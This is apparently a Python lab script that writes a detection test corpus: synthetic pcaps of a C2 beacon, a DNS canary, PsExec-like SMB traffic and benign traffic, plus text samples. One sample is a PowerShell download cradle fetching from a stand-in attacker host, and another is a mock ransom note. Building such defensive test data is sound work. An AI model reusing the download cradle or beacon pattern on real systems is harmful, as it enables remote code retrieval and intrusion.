#!/usr/bin/env python3
"""Lab 04-14: write the detection test corpus (pcaps + harmless text samples) into <outdir>.

  make_samples.py <outdir>
Positive pcaps: beacon, canary (DNS token with mixed case), honeypot, psexec (UTF-16LE service name in an SMB-like
payload). Negative pcap: benign (normal HTTPS-like, DNS and SMB traffic to real servers). Text samples: dropper,
note (upper-case ransom note), benign-admin (documentation that mentions the function name).
Nothing is sent on the network and none of the samples execute. Requires scapy.
"""
import os
import sys

from scapy.all import DNS, DNSQR, IP, TCP, UDP, Raw, wrpcap

T = [1767100000.0]


def session(pkts, src, sport, dst, dport, payload=b"", reply=b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok"):
    def add(p):
        T[0] += 0.05
        p.time = T[0]
        pkts.append(p)
    c, s = 1000, 5000
    add(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="S", seq=c))
    add(IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="SA", seq=s, ack=c + 1))
    add(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="A", seq=c + 1, ack=s + 1))
    if payload:
        add(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="PA", seq=c + 1, ack=s + 1) / Raw(payload))
        add(IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="PA", seq=s + 1, ack=c + 1 + len(payload)) / Raw(reply))
        c, s = c + len(payload), s + len(reply)
    add(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="FA", seq=c + 1, ack=s + 1))
    add(IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="FA", seq=s + 1, ack=c + 2))
    add(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="A", seq=c + 2, ack=s + 2))


def dns(pkts, src, name):
    T[0] += 0.05
    q = IP(src=src, dst="10.0.110.10") / UDP(sport=53001, dport=53) / DNS(id=7, rd=1, qd=DNSQR(qname=name))
    q.time = T[0]
    pkts.append(q)


def smb_like(text):
    body = b"\xfeSMB" + b"\x00" * 60 + text.encode("utf-16-le")
    return b"\x00" + len(body).to_bytes(3, "big") + body


def main():
    out = sys.argv[1]
    os.makedirs(out, exist_ok=True)
    p = []
    session(p, "10.0.10.50", 49001, "203.0.113.200", 80,
            b"POST /api/checkin HTTP/1.1\r\nHost: cdn.attacker.example\r\nUser-Agent: LabBeacon/1.0\r\n"
            b"Content-Length: 11\r\n\r\nid=cl01-lab")
    wrpcap(f"{out}/beacon.pcap", p)
    p = []
    dns(p, "10.0.10.50", "cAnary-7F3a.corp.example.com")
    wrpcap(f"{out}/canary.pcap", p)
    p = []
    session(p, "10.0.10.60", 49100, "10.0.110.66", 445)
    wrpcap(f"{out}/honeypot.pcap", p)
    p = []
    session(p, "10.0.110.55", 49200, "10.0.110.40", 445, smb_like("\\\\10.0.110.40\\IPC$ svcctl PSEXESVC"),
            smb_like("ok"))
    wrpcap(f"{out}/psexec.pcap", p)
    p = []
    session(p, "10.0.10.50", 49300, "10.0.110.40", 443, b"\x16\x03\x01\x00\x05hello", b"\x16\x03\x03\x00\x02ok")
    session(p, "10.0.10.50", 49301, "198.51.100.10", 80,
            b"GET /updates/index.html HTTP/1.1\r\nHost: mirror.example.net\r\nUser-Agent: Mozilla/5.0\r\n\r\n")
    dns(p, "10.0.10.50", "intranet.corp.example.com")
    session(p, "10.0.10.50", 49302, "10.0.110.10", 445, smb_like("\\\\dc01\\SYSVOL"), smb_like("ok"))
    wrpcap(f"{out}/benign.pcap", p)
    files = {
        "dropper.txt": "# LAB-DROPPER-MARKER (harmless lab sample)\n$u='http://cdn.attacker.example/p'\n"
                       "function Invoke-LabPayload { (New-Object Net.WebClient).DownloadString($u) | Out-Null }\n",
        "note.txt": "LAB SIMULATION\nYOUR FILES ARE 'LOCKED'.\nContact RECOVERY@attacker.example (fictitious)\n",
        "benign-admin.txt": "Runbook: if EDR flags Invoke-LabPayload, isolate the host and open a ticket.\n"
                            "Never paste DownloadString( one-liners from the Internet.\n",
    }
    for name, text in files.items():
        with open(f"{out}/{name}", "w", encoding="utf-8") as fh:
            fh.write(text)
    print(f"samples written to {out}: 5 pcaps, {len(files)} text files")


if __name__ == "__main__":
    main()
